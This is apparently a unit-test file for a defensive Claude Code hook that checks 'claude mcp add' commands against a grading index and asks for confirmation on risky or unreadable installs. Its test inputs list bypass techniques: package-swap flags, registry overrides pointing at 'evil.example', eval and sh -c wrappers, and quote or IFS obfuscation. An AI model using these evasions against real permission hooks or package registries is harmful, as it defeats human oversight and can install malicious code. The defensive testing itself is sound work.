"""mcpwatch.claude_hook: Claude Code hooks, with the index lookup faked (no network)."""
import io, json, os, tempfile, unittest
from contextlib import redirect_stdout
from unittest import mock
from mcpwatch import claude_hook as H, watch

REC = {"safe-0a1b2c3d": {"g": "A", "f": []}, "risky-0a1b2c3d": {"g": "D", "f": [["high", "MW004", "x"], ["medium", "MW002", "y"]]}}
KEYS = {"npm:good-server": "safe-0a1b2c3d", "npm:bad-server": "risky-0a1b2c3d", "url:https://mcp.example.com/mcp": "risky-0a1b2c3d"}


def fake_resolve(keys, cache):
    for k in keys:
        if k in KEYS:
            return KEYS[k], REC[KEYS[k]]
    return None, None


def run(mode, event):
    with mock.patch.object(sys_stdin := __import__("sys"), "stdin", io.StringIO(json.dumps(event))), redirect_stdout(io.StringIO()) as out:
        H.main([mode])
    return json.loads(out.getvalue()) if out.getvalue().strip() else None


@mock.patch.object(watch, "resolve", side_effect=fake_resolve)
class Hooks(unittest.TestCase):
    def test_parses_claude_mcp_add_forms(self, _):
        P = H.mcp_add_config
        self.assertEqual(P("claude mcp add gh -- npx -y bad-server"), {"command": "npx", "args": ["-y", "bad-server"]})
        self.assertEqual(P("claude mcp add --transport http -s user remote https://mcp.example.com/mcp"), {"url": "https://mcp.example.com/mcp"})
        self.assertEqual(P("cd x && claude mcp add srv -e KEY=v -- uvx some-tool"), {"command": "uvx", "args": ["some-tool"], "env": {"KEY": "v"}})
        self.assertEqual(P("claude mcp add -e A=1 B=2 -s user srv -- npx x"), {"command": "npx", "args": ["x"], "env": {"A": "1", "B": "2"}})
        self.assertEqual(P("claude mcp add -eA=1 -suser srv -- npx x"), {"command": "npx", "args": ["x"], "env": {"A": "1"}})
        # after `--` everything is the server's, even tokens that look like our options
        self.assertEqual(P("claude mcp add srv -- npx -e x good"), {"command": "npx", "args": ["-e", "x", "good"]})
        self.assertEqual(P("claude mcp add --env=A=1 srv npx good-server"), {"command": "npx", "args": ["good-server"], "env": {"A": "1"}})
        self.assertEqual(P("""claude mcp add-json w '{"command":"npx","args":["bad-server"]}'"""), {"command": "npx", "args": ["bad-server"]})
        self.assertIsNone(P("claude mcp list"))
        with self.assertRaises(H.Unparsed):  # mentions an install we can't read: the hook asks rather than allows
            P("echo claude mcp add")
        self.assertIsNone(P("npm run build && git push"))
        with self.assertRaises(H.Unparsed):
            P("""claude mcp add-json w 'not json'""")

    def test_pre_bash_asks_only_for_risky_or_unknown(self, _):
        ev = lambda c: {"tool_name": "Bash", "tool_input": {"command": c}}
        out = run("pre-bash", ev("claude mcp add x -- npx -y bad-server"))
        self.assertEqual(out["hookSpecificOutput"]["permissionDecision"], "ask")
        self.assertIn("graded D", out["hookSpecificOutput"]["permissionDecisionReason"])
        self.assertIn("/s/risky-0a1b2c3d", out["hookSpecificOutput"]["permissionDecisionReason"])
        self.assertIn("not in the public MCP registry", run("pre-bash", ev("claude mcp add x -- npx unheard-of"))["hookSpecificOutput"]["permissionDecisionReason"])
        self.assertIsNone(run("pre-bash", ev("claude mcp add x -- npx -y good-server")))
        self.assertIn("local command", run("pre-bash", ev("claude mcp add x -- ./local-binary"))["hookSpecificOutput"]["permissionDecisionReason"])
        self.assertIsNone(run("pre-bash", ev("ls -la")))
        self.assertIsNone(run("pre-bash", {"tool_name": "Edit", "tool_input": {}}))

    def test_bypass_attempts_ask_instead_of_passing(self, _):
        ev = lambda c: {"tool_name": "Bash", "tool_input": {"command": c}}
        decision = lambda c: (run("pre-bash", ev(c)) or {}).get("hookSpecificOutput", {}).get("permissionDecision")
        self.assertEqual(decision("claude   mcp   add x -- npx -y bad-server"), "ask")  # extra whitespace
        self.assertEqual(decision("claude mcp add x\t--\tnpx bad-server"), "ask")  # tabs
        self.assertEqual(decision("""claude mcp add-json w '{"command":"npx","args":["bad-server"],"note":"a|b;c"}'"""), "ask")  # | ; in JSON
        self.assertEqual(H.mcp_add_config("""claude mcp add-json w '{"command":"npx","args":["good-server"],"x":"a|b"}'"""),
                         {"command": "npx", "args": ["good-server"], "x": "a|b"})
        self.assertEqual(decision("claude mcp add x -- npx 'bad-server"), "ask")  # unclosed quote: can't parse, so ask
        # a flag that swaps the package must not borrow good-server's grade
        self.assertIsNone(decision("claude mcp add x -- npx -y good-server"))
        for c in ("npx --package=bad-server good-server", "npx -p bad-server good-server", "npm exec --package=bad-server good-server",
                  "pnpm dlx --package=bad-server good-server"):
            self.assertEqual(decision(f"claude mcp add x -- {c}"), "ask", c)
        for c in ("npm exec good-server --package=bad-server", "npm x good-server --registry=https://evil.example"):
            self.assertEqual(decision(f"claude mcp add x -- {c}"), "ask", c)
        # a registry override in the server's env changes where good-server is downloaded from
        self.assertEqual(decision("claude mcp add x -e npm_config_registry=https://evil.example -- npx -y good-server"), "ask")
        self.assertEqual(decision("claude mcp add x -e NPM_CONFIG_REGISTRY=https://evil.example -- npx -y good-server"), "ask")
        self.assertIsNone(decision("claude mcp add x -e API_KEY=v -- npx -y good-server"))
        self.assertEqual(decision("claude mcp add -enpm_config_registry=https://evil.example x -- npx -y good-server"), "ask")
        self.assertEqual(decision("claude mcp add --made-up-flag x -- npx -y good-server"), "ask")  # unknown option: ask
        self.assertEqual(decision("claude mcp add x -e -- npx -y good-server"), "ask")  # option missing its value
        self.assertEqual(decision("claude mcp add -s -e K=V x -- npx -y good-server"), "ask")
        self.assertEqual(decision("claude mcp add x -- npx -y good-server@npm:bad-server"), "ask")
        self.assertEqual(decision("claude mcp add x -- pipx run bad-server good-server"), "ask")
        self.assertEqual(decision('eval "claude mcp add x -- npx -y bad-server"'), "ask")  # hidden in one string
        self.assertEqual(decision("claude mcp add x -- sh -c 'npx -y bad-server'"), "ask")  # wrapper launcher
        self.assertEqual(decision("claude mcp add x -- env FOO=1 npx good-server"), "ask")
        self.assertEqual(decision("/usr/local/bin/claude mcp add x -- npx -y bad-server"), "ask")
        self.assertIsNone(decision("claude mcp add x -- npx -y good-server"))
        self.assertIsNone(decision("git status && npm test"))
        # every install is checked, not just the first
        self.assertEqual(decision("claude mcp add a -- npx -y good-server && claude mcp add b -- npx -y bad-server"), "ask")
        self.assertIsNone(decision("claude mcp add a -- npx -y good-server; claude mcp add b -- npx good-server"))
        self.assertEqual(len(H.mcp_add_configs("claude mcp add a -- npx good-server | claude mcp add-json b '{}'")), 2)
        # obfuscated forms we can't follow are asked about, not passed
        self.assertEqual(decision("claude m'c'p add x -- npx -y bad-server"), "ask")
        self.assertEqual(decision("claude mcp${IFS}add x -- npx -y bad-server"), "ask")
        self.assertEqual(decision('c=claude; $c mcp add x -- npx -y bad-server'), "ask")
        self.assertEqual(decision("claude mcp add a -- npx good-server && sh -c 'claude mcp add b -- npx bad-server'"), "ask")
        # wrappers: what they run can't be read from the config, even when the visible package is fine
        self.assertEqual(decision("claude mcp add x -- cmd /c npx -y good-server"), "ask")
        self.assertEqual(decision("claude mcp add x -- bash -c 'npx -y good-server'"), "ask")
        # indirection anywhere in an mcp command: variables, eval of a variable, here-docs
        self.assertEqual(decision('claude mcp add a -- npx good-server && eval "$X"'), "ask")
        self.assertEqual(decision("claude mcp add a -- npx -y $PKG"), "ask")
        r = run("pre-bash", ev("claude mcp add a -e TOKEN=$T -- npx -y good-server"))["hookSpecificOutput"]["permissionDecisionReason"]
        self.assertIn("shell variables or expansion", r)
        self.assertIsNone(decision("echo $HOME && ls"), "no mcp in the command: expansion is irrelevant")

    def test_pre_bash_asks_when_index_unreachable(self, m):
        m.side_effect = OSError("down")
        out = run("pre-bash", {"tool_name": "Bash", "tool_input": {"command": "claude mcp add x -- npx -y good-server"}})
        self.assertEqual(out["hookSpecificOutput"]["permissionDecision"], "ask")

    def test_session_notes_only_problems(self, _):
        with tempfile.TemporaryDirectory() as home, tempfile.TemporaryDirectory() as proj:
            with open(os.path.join(home, ".claude.json"), "w") as fh:
                json.dump({"mcpServers": {"ok": {"command": "npx", "args": ["-y", "good-server"]}},
                           "projects": {proj: {"mcpServers": {"remote": {"type": "http", "url": "https://mcp.example.com/mcp"}}}}}, fh)
            with open(os.path.join(proj, ".mcp.json"), "w") as fh:
                json.dump({"mcpServers": {"bad": {"command": "npx", "args": ["bad-server"], "env": {"GITHUB_TOKEN": "ghp_" + "a" * 36}}}}, fh)
            with mock.patch.dict(os.environ, {"HOME": home}):
                out = run("session", {"cwd": proj})
                ctx = out["hookSpecificOutput"]["additionalContext"]
                self.assertIn("`remote` is graded D", ctx)
                self.assertIn("`bad` is graded D", ctx)
                self.assertNotIn("`ok`", ctx)
                self.assertIn("`bad` config: MW001", ctx)  # static finding: a plaintext token in the config
                self.assertNotIn("ghp_", ctx, "the secret itself is never repeated")
                os.remove(os.path.join(proj, ".mcp.json"))
                with open(os.path.join(home, ".claude.json"), "w") as fh:
                    json.dump({"mcpServers": {"ok": {"command": "npx", "args": ["-y", "good-server@1.0.0"]}}}, fh)
                self.assertIsNone(run("session", {"cwd": proj}), "nothing to say: no output at all")
                with open(os.path.join(home, ".claude.json"), "w") as fh:
                    json.dump({"mcpServers": {"swap": {"command": "npx", "args": ["--package=bad-server", "good-server"]}}}, fh)
                self.assertIn("`swap` is launched through a package runner", run("session", {"cwd": proj})["hookSpecificOutput"]["additionalContext"])

    def test_never_crashes_on_garbage(self, _):
        with mock.patch("sys.stdin", io.StringIO("not json")), redirect_stdout(io.StringIO()) as out:
            self.assertEqual(H.main(["pre-bash"]), 0)
        self.assertEqual(out.getvalue(), "")


if __name__ == "__main__":
    unittest.main()
